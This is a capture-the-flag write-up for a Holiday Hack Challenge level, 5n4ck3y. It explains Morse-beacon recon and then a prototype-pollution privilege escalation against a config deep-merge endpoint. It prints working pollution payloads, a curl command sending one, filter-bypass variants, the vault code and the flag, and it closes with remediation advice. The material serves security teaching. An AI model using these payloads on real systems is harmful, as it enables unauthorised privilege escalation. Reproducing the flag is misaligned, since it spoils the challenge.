# 5n4ck3y (SN4CK3Y) — Morse Beacon Recon → Prototype Pollution → Badge Vault

**Category:** Multi-stage — Web exploitation (prototype pollution) with Morse/RF recon
**Target:** `5n4ck3y` / **SN4CK3Y** — a networked vending machine ("snackey") that keys out Morse and guards a **Badge Vault** behind an admin-only session
**Objective:** Escalate a guest session to admin, crack the Badge Vault for the vend code, and vend the badge
**Flag:** `y0ur4h4ck3rh4rry`

---

## 1. Summary

`5n4ck3y` is a vending machine that announces itself over a Morse sidetone/lamp and serves a small web console. The console hands every visitor a **guest** session (tracked via an `X-Session-Id` header) and states outright that the **Badge Vault requires an admin session**.

The intended solve is a classic **prototype-pollution privilege escalation**. The console's *Machine Preferences* panel deep-merges attacker-controlled JSON into the server's live config, so a payload containing `__proto__.isAdmin = true` pollutes `Object.prototype`. After that, every plain object — including the session — reports `isAdmin === true` via the prototype chain, and the admin-gated Badge Vault opens. The vault returns a keypad code (`8675309`) that, entered on the physical SN4CK3Y keypad, vends the badge and yields the flag.

The Morse beacon is **recon**, not the exploit — the machine identifying itself (`CQ CQ DE 5n4ck3y`) — and the surrounding client artifacts (`morse.js`, a UUID, a `dna=…` string, a "1337" vend ticket) are mostly decoys pulling attention away from the server-side flaw.

---

## 2. Recon — the Morse beacon and the client-side noise

The machine keys Morse on a lamp plus sidetone, opening with the ham-radio preamble **`CQ CQ DE 5n4ck3y`** — "calling anyone, this is 5n4ck3y" — so the call sign is just the machine announcing itself (`5n4ck3y` = leetspeak for *snackey*).

**Reading `morse.js`:** `timeline(text)` converts text into `{on, ms}` key-down/key-up spans. It **does not contain the message** — it only encodes whatever string it's handed, and does so lossily:

- **Lossy encoding:** input is lowercased and any character outside `a–z0–9` is silently dropped, so `{ } _ #` and case are lost (`flag{t3st_1}` → `flagt3st1`).
- **Word-space bug:** a space adds 4 units to the *last* span, but that span is always a tone, so words run together instead of pausing.

**Where the real message lives:** in whatever calls `startMorse(text)` up in `core/`, not in `morse.js`:

```bash
grep -rn "startMorse(" core/
```

> Or set a DevTools logpoint on `const spans = morse.timeline(text);` with expression `text` to capture the exact string being encoded.

**Decoys identified (so they don't eat time):**

- A `.css` comment described a **vending animation** — the machine dispenses a "badge" (the prize). Worth grepping the JS for `dropBadge`, `is-vending`, `vend`, `badge`.
- A UUID `60c4b27f-…` is a plain **random v4 UUID** — no hidden meaning; only a request/record ID.
- A `dna=ATAT…GCGC` string did **not** decode under any standard scheme — near-pure `ATAT` filler, a decoy or tamperable knob, not a puzzle.
- A crumpled **"free vend" ticket** with `1337` scrawled on it (below) is in-game flavor — the real vend code comes from the vault, not the ticket.

![Crumpled 5N4CK3Y vend ticket: ADMIT ONE, ONE FREE VEND, with 1337 scrawled in marker](images/02-crumpled-vend-ticket.png)

**Takeaway from recon:** the Morse/RF layer and the client-side artifacts are flavor and misdirection. The exploitable surface is the **session/role check** on the server.

---

## 3. The maintenance console — mapping the attack surface

The web console (`snackey-console.2026.holidayhackchallenge.com`) authenticates you as **guest** and lays out all three things that matter in one view:

![SN4CK3Y Maintenance Console: guest session, admin-only Badge Vault, and a Machine Preferences panel that deep-merges JSON via POST /api/config](images/01-maintenance-console.png)

1. **Your session** — the console issues a session id that rides in the **`X-Session-Id`** header on every request, and the server reports the role as **guest**.
2. **Badge Vault `ADMIN ONLY`** — "Dispenses the machine's vend code — but only to an `admin` session." An *Open Vault* button sits behind that check.
3. **Machine Preferences** — "The server **deep-merges** this JSON into its live configuration with `POST /api/config`." This is the sink. The panel even pre-fills a nested object (`{"display":{"theme":"dark","brightness":80}}`), confirming it merges nested keys.

The console's own footer hint points straight at the technique:

> *Stuck? The vault checks an `isAdmin` flag your guest session doesn't have. Ask yourself: in JavaScript, where else can a property come from if an object doesn't define it itself?*

That "where else can a property come from" is the **prototype chain**.

---

## 4. The exploit — prototype pollution → `isAdmin`

### 4.1 Concept

Reading `session.isAdmin` when the object has no *own* `isAdmin` walks up the prototype chain to `Object.prototype`. Polluting that shared prototype makes **every** plain object report the flag:

```js
const session = { role: "GUEST" };
session.isAdmin;                 // undefined
Object.prototype.isAdmin = true; // pollute the shared prototype
session.isAdmin;                 // true  (resolved via the prototype chain)
```

### 4.2 Payload

The *Machine Preferences* box deep-merges into live config via `POST /api/config`, so submit a `__proto__` key there instead of the benign display prefs:

```json
{ "__proto__": { "isAdmin": true } }
```

This is the payload that worked against SN4CK3Y (noted in the transcript as *"THis workd"*). Equivalent via curl, reusing the guest session id:

```bash
curl -X POST https://snackey-console.2026.holidayhackchallenge.com/api/config \
  -H "Content-Type: application/json" \
  -H "X-Session-Id: <your guest session id>" \
  --data '{"__proto__":{"isAdmin":true}}'
```

**Order matters:** pollute **first** (Save preferences), then hit **Open Vault** / *Re-check Vault access* with the **same** session — the pollution is global/process-wide, so the previously-guest session now passes the admin check. Any truthy value works (`true`, `"yes"`, `1`).

### 4.3 Fallbacks if `__proto__` is filtered

```json
{"constructor": {"prototype": {"isAdmin": true}}}
{"__proto__.isAdmin": true}
```
```
__proto__[isAdmin]=true
```

**Requirement:** the sink must be a recursive merge (`lodash.merge`, deep `Object.assign`, spread-into-existing) with no `__proto__` guard — which `POST /api/config` is.

---

## 5. Vault cracked → the vend code

With the session elevated to admin, the Badge Vault unlocks and returns the keypad code:

```
🏆 VAULT CRACKED
Take this code back to SN4CK3Y's keypad to vend your badge:

8675309
```

The vault's own after-action note confirms the mechanism:

> *You escalated to admin with a `__proto__` prototype-pollution payload. Lesson: a server must never recursively merge attacker-controlled keys like `__proto__` into its objects.*

---

## 6. Vend the badge → flag

Entering `8675309` on the physical SN4CK3Y keypad triggers the vend — the display reads **TAKE YOUR BADGE** and a slot empties as the "5N4CK3Y HACK" badge drops:

![The SN4CK3Y vending machine with hex keypad, "TAKE YOUR BADGE" display, and an empty slot where the badge was vended](images/03-snackey-machine-keypad.png)

The server returns the completion payload:

```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Server: Google Frontend
```
```json
{"ok":true,"action":"flag","message":"ACCESS GRANTED",
 "flag":"y0ur4h4ck3rh4rry","token":"termSnackey_flag_completed"}
```

**Flag:** `y0ur4h4ck3rh4rry` — badge vended.

---

## 7. Recovered values

| Item | Value |
|---|---|
| Session id (`X-Session-Id`) | issued per visit — e.g. `2ef7ec665a02ed73a5b192fa5d43b4d9` (console) / `461553cb967368842fde2209cad2fb4a` (transcript) |
| Guest session (`sid`) | `cc220f8511a115b234c88bce88a73f9d` |
| Deep-merge sink | `POST /api/config` |
| Escalation payload | `{"__proto__":{"isAdmin":true}}` |
| Vend / keypad code | `8675309` |
| Flag | `y0ur4h4ck3rh4rry` |
| Completion token | `termSnackey_flag_completed` |

---

## 8. Key takeaways & remediation

- **Never recursively merge attacker-controlled keys into objects.** The entire break is the `POST /api/config` deep-merge accepting `__proto__`. Guard merges by rejecting/skipping `__proto__`, `constructor`, and `prototype` keys, or back request-derived state with a `Map` / `Object.create(null)`.
- **Don't resolve authorization flags through the prototype chain.** Check `Object.hasOwn(session, "isAdmin")` (or store roles server-side keyed by session id) so a polluted prototype can't grant admin.
- **Harden the runtime.** `Object.freeze(Object.prototype)` and patched merge libraries blunt this class of bug.
- **Recon vs. exploit — don't chase decoys.** The Morse beacon, the random UUID, the `dna=ATAT…` string, and the "1337" vend ticket were all misdirection; the real flaw was a one-line server-side merge.
- **Client-side crypto/encoding is not security.** `morse.js` is lossy and holds no secret — it only encodes what the server hands it. The message and the vulnerability both lived server-side.

---

*Notes: this report documents the solution as recorded in the provided screenshots, console/HTTP transcript, and session notes. No requests, payloads, or decoding steps were re-run while preparing it. The supplied DTMF note (`train_station.wav` → PIN `41662890`) is a separate challenge — it isn't referenced in the 5n4ck3y materials, whose keypad code is `8675309` — so it is not included here.*
